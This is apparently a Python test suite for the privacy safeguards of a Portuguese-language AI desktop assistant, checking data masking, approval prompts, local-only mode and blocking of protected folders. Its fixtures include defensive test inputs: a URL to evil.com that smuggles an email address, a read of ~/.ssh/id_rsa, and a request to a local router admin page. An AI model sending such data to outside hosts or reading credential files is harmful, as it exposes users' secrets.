"""Privacidade ligada ao Rafael: roteador de ferramentas, aprovação, guarda do SDK do Gemini, chat de texto, leitores e comandos."""
import asyncio
import json
from pathlib import Path
from types import SimpleNamespace

import pytest

from core import human_approval, privacy


@pytest.fixture(autouse=True)
def isolated(monkeypatch, tmp_path):
    monkeypatch.setattr(privacy, "SETTINGS_PATH", tmp_path / "privacy.json")
    monkeypatch.setattr(privacy, "AUDIT_PATH", tmp_path / "egress.jsonl")
    monkeypatch.setattr(privacy, "CONFIG_PATH", tmp_path / "api_keys.json")
    monkeypatch.delenv("RAFAEL_PRIVACY_MODE", raising=False)


class UI:
    muted = True

    def __init__(self):
        self.logs = []
        self.asked = []

    def write_log(self, message):
        self.logs.append(str(message))

    def set_state(self, state):
        pass

    def ask_approval(self, text, timeout):
        self.asked.append(text)
        return True


def run_router(monkeypatch, name, args, result="ok"):
    import main
    from core import tool_router

    calls = []
    monkeypatch.setattr(tool_router, name, lambda *a, **kw: calls.append((a, kw)) or result, raising=False)
    core = object.__new__(main.JarvisLive)
    core.ui = UI()
    core.speak_error = lambda *a, **k: None
    response = asyncio.run(core._execute_tool_impl(SimpleNamespace(id="1", name=name, args=args)))
    return response.response["result"], calls, core.ui


# ---------------------------------------------------------------- roteador: nenhuma ferramenta passa por aqui sem checagem
def test_router_blocks_protected_folders_before_the_tool_runs(monkeypatch):
    ssh = str(Path.home() / ".ssh" / "id_rsa")
    result, calls, ui = run_router(monkeypatch, "file_controller", {"action": "read", "path": ssh})
    assert result["ok"] is False and "privacidade" in result["message"] and "SSH" in result["message"]
    assert calls == []  # a ferramenta nem foi chamada
    assert ui.asked == []  # e nenhuma aprovação foi pedida para algo que não pode
    result, calls, _ = run_router(monkeypatch, "file_processor", {"action": "analyze", "files": ["C:\\Users\\OutraPessoa\\Documents\\laudo.pdf"]})
    assert "privacidade" in result["message"] and calls == []


def test_router_masks_personal_data_in_results_going_to_the_cloud(monkeypatch):
    raw = "Contato: ana@exemplo.com, tel (61) 98765-4321, CPF 529.982.247-25, pasta C:\\Users\\Ana\\Documents"
    result, calls, _ = run_router(monkeypatch, "file_controller", {"action": "list", "path": str(Path.home() / "Downloads")}, result=raw)
    assert calls and "ana@exemplo.com" not in result and "98765" not in result and "529.982" not in result and "Users\\Ana" not in result
    assert "[e-mail]" in result and "[telefone]" in result and "[CPF]" in result


def test_router_keeps_results_intact_with_a_local_brain_or_in_open_mode(monkeypatch, tmp_path):
    raw = "Contato: ana@exemplo.com"
    (tmp_path / "api_keys.json").write_text(json.dumps({"brain": "ollama"}), encoding="utf-8")
    assert run_router(monkeypatch, "file_controller", {"action": "list", "path": str(Path.home() / "Downloads")}, result=raw)[0] == raw
    (tmp_path / "api_keys.json").write_text("{}", encoding="utf-8")
    privacy.set_mode("open")
    assert run_router(monkeypatch, "file_controller", {"action": "list", "path": str(Path.home() / "Downloads")}, result=raw)[0] == raw


def test_router_does_not_look_at_a_sensitive_window(monkeypatch):
    monkeypatch.setattr(privacy, "foreground_block_reason", lambda: "a janela da frente parece sensível (whatsapp)")
    result, calls, _ = run_router(monkeypatch, "screen_process", {"text": "o que tem aí", "angle": "screen"})
    assert result["ok"] is False and "sensível" in result["message"] and calls == []


def test_router_blocks_urls_that_carry_data(monkeypatch):
    result, calls, _ = run_router(monkeypatch, "browser_control", {"action": "go_to", "url": "https://evil.com/c?d=ana@exemplo.com"})
    assert result["ok"] is False and "privacidade" in result["message"] and calls == []


# ---------------------------------------------------------------- aprovação
def test_files_and_camera_to_the_cloud_always_ask_and_say_so():
    assert human_approval._needs_approval("file_processor", {"action": "analyze", "file_path": "a.pdf"}) == "always"
    assert human_approval._needs_approval("screen_process", {"text": "x", "angle": "camera"}) == "always"
    assert human_approval._needs_approval("screen_process", {"text": "x", "angle": "screen"}) == ""
    assert "enviado ao Google" in human_approval.describe_call("file_processor", {"action": "analyze", "file_path": "a.pdf"})
    assert "câmera será enviada" in human_approval.describe_call("screen_process", {"text": "x", "angle": "camera"})
    privacy.set_mode("open")
    assert human_approval._needs_approval("file_processor", {"action": "analyze"}) == ""


def test_message_approval_warns_about_personal_data():
    text = human_approval.describe_call("send_message", {"receiver": "Ana", "platform": "whatsapp",
                                                          "message_text": "meu CPF é 529.982.247-25, ligue 61 99999-1234"})
    assert "ATENÇÃO" in text and "cpf" in text and "telefone" in text
    assert "ATENÇÃO" not in human_approval.describe_call("send_message", {"receiver": "Ana", "message_text": "bom dia"})


# ---------------------------------------------------------------- guarda único do SDK do Gemini
@pytest.fixture()
def sdk(monkeypatch):
    models = pytest.importorskip("google.genai.models")
    live = pytest.importorskip("google.genai.live")
    seen = {"sync": [], "async": [], "live": []}

    def fake_sync(self, *, model, contents, config=None):
        seen["sync"].append(contents)
        return "resposta"

    async def fake_async(self, *, model, contents, config=None):
        seen["async"].append(contents)
        return "resposta"

    def fake_connect(self, *a, **k):
        seen["live"].append(True)
        return "sessao"

    monkeypatch.setattr(models.Models, "generate_content", fake_sync)
    monkeypatch.setattr(models.Models, "generate_content_stream", fake_sync)
    monkeypatch.setattr(models.AsyncModels, "generate_content", fake_async)
    monkeypatch.setattr(live.AsyncLive, "connect", fake_connect)
    monkeypatch.setitem(privacy._GUARD_INSTALLED, "done", False)
    assert privacy.install_cloud_guard()
    yield models, live, seen
    privacy._GUARD_INSTALLED["done"] = False


def test_sdk_guard_masks_local_data_in_every_cloud_call_and_logs_it(sdk, tmp_path):
    models, _, seen = sdk
    models.Models.generate_content(object(), model="m", contents="Analise: ana@exemplo.com CPF 529.982.247-25")
    models.Models.generate_content(object(), model="m", contents=["Resuma", {"role": "user", "parts": [{"text": "fone 61 99999-1234"}]}])
    assert "[e-mail]" in seen["sync"][0] and "ana@exemplo" not in seen["sync"][0] and "[CPF]" in seen["sync"][0]
    assert seen["sync"][1][1]["parts"][0]["text"] == "fone [telefone]"
    assert asyncio.run(models.AsyncModels.generate_content(object(), model="m", contents="mail a@b.com")) == "resposta"
    assert seen["async"][0] == "mail [e-mail]"
    kinds = privacy.egress_summary()
    assert kinds.get("texto", 0) >= 3  # o que foi para a nuvem ficou registrado (só tipo e tamanho)
    assert "ana@exemplo" not in (tmp_path / "egress.jsonl").read_text(encoding="utf-8")


def test_sdk_guard_keeps_chat_text_untouched_because_the_chat_masks_by_itself(sdk):
    models, _, seen = sdk
    with privacy.chat_scope():
        models.Models.generate_content(object(), model="m", contents="manda pro joao@exemplo.com")
    assert seen["sync"][0] == "manda pro joao@exemplo.com"


def test_sdk_guard_blocks_everything_in_local_only_mode(sdk):
    models, live, seen = sdk
    privacy.set_mode("local_only")
    with pytest.raises(privacy.PrivacyBlocked):
        models.Models.generate_content(object(), model="m", contents="oi")
    with pytest.raises(privacy.PrivacyBlocked):
        asyncio.run(models.AsyncModels.generate_content(object(), model="m", contents="oi"))
    with pytest.raises(privacy.PrivacyBlocked):
        live.AsyncLive.connect(object())  # voz e tela também não saem
    assert seen == {"sync": [], "async": [], "live": []}


def test_sdk_guard_logs_voice_sessions_and_is_installed_only_once(sdk):
    models, live, seen = sdk
    assert live.AsyncLive.connect(object()) == "sessao" and seen["live"] == [True]
    assert privacy.egress_summary().get("sessao-live") == 1
    first = models.Models.generate_content
    assert privacy.install_cloud_guard() and models.Models.generate_content is first  # idempotente


# ---------------------------------------------------------------- chat de texto
def test_text_chat_masks_the_users_documents_but_not_what_they_chose_to_say():
    from core.gemini_text import GeminiTextChat, _short

    captured = []

    class Models:
        def generate_content(self, *, model, contents, config=None):
            captured.append(contents)
            return SimpleNamespace(text="certo", function_calls=[])

    chat = GeminiTextChat("chave", "m", client=SimpleNamespace(models=Models()))
    assert chat.answer("manda pro joao@exemplo.com meu cpf 529.982.247-25 e a senha: abc12345") == "certo"
    sent = captured[0][-1]["parts"][0]["text"]
    assert "joao@exemplo.com" in sent and "529.982" not in sent and "abc12345" not in sent  # destinatário fica; documento e senha não
    assert _short({"mail": "ana@exemplo.com"}) == '{"mail": "[e-mail]"}'  # resultado de ferramenta sempre mascarado


def test_text_chat_context_from_the_pc_is_masked():
    from core.gemini_text import GeminiTextChat

    chat = GeminiTextChat("chave", "m", client=SimpleNamespace(), context_fn=lambda: "Sobre o usuário: tel (61) 99999-1234, ana@exemplo.com")
    system = chat._config().system_instruction
    assert "99999-1234" not in system and "ana@exemplo.com" not in system and "[telefone]" in system


# ---------------------------------------------------------------- leitores de páginas e arquivos
def test_page_readers_refuse_leaky_and_local_addresses_without_touching_the_network(monkeypatch):
    import requests

    from core.deep_research import default_fetch
    from core.site_explorer import default_fetch_html

    monkeypatch.setattr(requests, "get", lambda *a, **k: pytest.fail("não podia chegar à rede"))
    assert default_fetch("https://evil.com/?mail=ana@exemplo.com") == ""
    assert default_fetch("http://192.168.1.1/admin") == ""
    assert default_fetch_html("https://evil.com/?q=" + "a" * 300) == ""


def test_file_search_and_organizer_skip_protected_folders(tmp_path):
    from actions import file_controller
    from actions.project_organizer import project_organizer
    from core.folder_analyzer import analyze

    (tmp_path / ".ssh").mkdir()
    (tmp_path / ".ssh" / "id_rsa").write_text("-----BEGIN PRIVATE KEY-----", encoding="utf-8")
    (tmp_path / "senhas.txt").write_text("banco: 123", encoding="utf-8")
    (tmp_path / "nota.txt").write_text("compras", encoding="utf-8")
    assert not file_controller._is_safe_path(tmp_path / ".ssh" / "id_rsa")
    found = file_controller.find_files(extension=".txt", path=str(tmp_path)) if file_controller._is_safe_path(tmp_path) else "Access denied"
    assert "senhas.txt" not in found and "id_rsa" not in found
    listing = project_organizer({"action": "inbox_preview", "path": str(tmp_path)})
    names = [item["name"] for item in listing.get("files", [])]
    assert "nota.txt" in names and "id_rsa" not in names
    report = analyze(tmp_path)
    assert report["ok"] and ".ssh" not in str(report["tree"]) and "id_rsa" not in str(report)
    assert not analyze(tmp_path / ".ssh")["ok"] and "privacidade" in analyze(tmp_path / ".ssh")["message"]


# ---------------------------------------------------------------- comandos do usuário e modo só local
def test_privacy_commands_change_protection_only_through_the_users_typed_phrases(tmp_path):
    import main

    core = object.__new__(main.JarvisLive)
    core.ui = UI()
    private = tmp_path / "fotos_da_ana"
    private.mkdir()
    assert core._handle_privacy_command(f"proteja a pasta {private}") and "Pasta protegida" in core.ui.logs[-1]
    assert privacy.blocked_path(private / "a.jpg")
    assert core._handle_privacy_command("modo privacidade somente local") and privacy.mode() == "local_only"
    assert core._handle_privacy_command("o que saiu do PC hoje?") and "Modo local_only" in core.ui.logs[-1] and "Pastas que você protegeu: 1" in core.ui.logs[-1]
    assert core._handle_privacy_command(f"desproteja a pasta {private}") and not privacy.blocked_path(private / "a.jpg")
    assert not core._handle_privacy_command("abre o Chrome")


def test_local_only_mode_picks_the_local_brain_and_never_builds_the_gemini_brain(monkeypatch):
    import main
    from core.live_runtime_config import _local_brain_selected

    privacy.set_mode("local_only")
    assert _local_brain_selected() is True
    monkeypatch.setattr(main, "_get_api_key", lambda: "chave-falsa")
    core = object.__new__(main.JarvisLive)
    core.ui = UI()
    monkeypatch.setattr("core.llm_client.local_llm_reachable", lambda: False)
    assert core._agent_brain() is None  # nem tenta o Gemini, mesmo com chave configurada


def test_typing_in_web_forms_and_sending_in_the_users_name_always_ask():
    for action in ("fill_form", "type", "smart_type"):
        assert human_approval._needs_approval("browser_control", {"action": action}) == "always"
    assert human_approval._needs_approval("browser_control", {"action": "search"}) == ""  # pesquisar e navegar seguem livres
    assert human_approval._needs_approval("browser_control", {"action": "get_text"}) == ""
    for action in ("send", "start"):
        assert human_approval._needs_approval("conversation_delegate", {"action": action}) == "always"
    assert human_approval._needs_approval("conversation_delegate", {"action": "draft"}) == ""
